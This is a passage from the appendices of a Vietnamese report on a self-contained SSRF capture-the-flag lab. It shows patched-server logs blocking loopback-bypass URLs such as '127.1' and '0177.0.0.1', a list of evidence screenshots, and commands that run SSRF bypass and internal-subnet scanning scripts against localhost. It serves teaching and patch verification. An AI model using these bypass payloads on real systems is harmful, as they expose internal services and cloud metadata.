$ docker compose logs --no-color web-dmz-patched | grep "SSRF bị chặn" | head -3
web-dmz-patched | [2026-11-01 15:33:05,429] WARNING in app_patched: SSRF bị chặn |
    ip=172.20.0.2 | url='http://127.0.0.1:5000/admin/flag1' |
    lý do=IP đích '127.0.0.1' nằm trong dải bị chặn (private/loopback/link-local)
web-dmz-patched | [2026-11-01 15:33:05,431] WARNING in app_patched: SSRF bị chặn |
    ip=172.20.0.2 | url='http://127.1:5000/admin/flag1' | ...
web-dmz-patched | [2026-11-01 15:33:05,433] WARNING in app_patched: SSRF bị chặn |
    ip=172.20.0.2 | url='http://0177.0.0.1:5000/admin/flag1' | ...

$ docker compose logs --no-color web-dmz-patched | grep -c "SSRF bị chặn"
30
```

## Phụ lục C — Danh mục hình ảnh cần chèn

| Tên file | Nội dung | Mục tham chiếu |
|---|---|---|
| `evidence/h4-1-architecture.png` | Sơ đồ kiến trúc 2 network, 3 service | Hình 4.1 |
| `evidence/h5-1-ch1-flag.png` | Terminal chạy `exploit_ch1_bypass.py` ra FLAG1 | Hình 5.1 |
| `evidence/h5-2-ch2-metadata.png` | Terminal chạy `exploit_ch2_scanner.py` ra metadata + FLAG2 | Hình 5.2 |
| `evidence/h6-1-test-patch-pass.png` | `test_patch.py` trên cổng 5001, exit 0 | Hình 6.1 |
| `evidence/h6-2-test-patch-fail.png` | `test_patch.py` trên cổng 5000, exit 1 | Hình 6.2 |
| `evidence/h6-3-logs.png` | *(tuỳ chọn)* log WARNING phát hiện SSRF | Mục 6.3 |
| `evidence/h7-1-burp.png` | *(tuỳ chọn)* request do server thực hiện, bắt bằng Burp | Mục 7.1 |

Hướng dẫn chụp: xem `docs/report/evidence/README.md`.

## Phụ lục D — Hướng dẫn tái hiện nhanh (kiểm tra tính lặp lại)

```bash
# 0. Yêu cầu: Docker + Docker Compose, Python 3.9+ (hoặc dùng container)
docker compose down -v         # xoá sạch trạng thái cũ
docker compose up --build -d --wait
docker compose ps              # chờ 3 service (healthy)

# 1. Challenge 1
python3 exploits/exploit_ch1_bypass.py --target http://localhost:5000

# 2. Challenge 2
python3 exploits/exploit_ch2_scanner.py --target http://localhost:5000 \
    --subnet 172.21.0.0/24 --port 8080 --threads 64

# 3. Bản vá (PASS) và negative control (FAIL)
python3 exploits/test_patch.py --target http://localhost:5001 ; echo "exit=$?"
python3 exploits/test_patch.py --target http://localhost:5000 ; echo "exit=$?"

# 4. Dọn
docker compose down
```

**Nếu máy không có `requests`** (ví dụ Python hệ thống không kèm pip), chạy
script trong container đã có sẵn thư viện:

```bash
MSYS_NO_PATHCONV=1 docker run --rm --network ctf_ssrf_dmz-net \
  -v "$PWD/exploits:/exploits:ro" ctf_ssrf-web-dmz \
  python /exploits/test_patch.py --target http://web-dmz-patched:5000
```
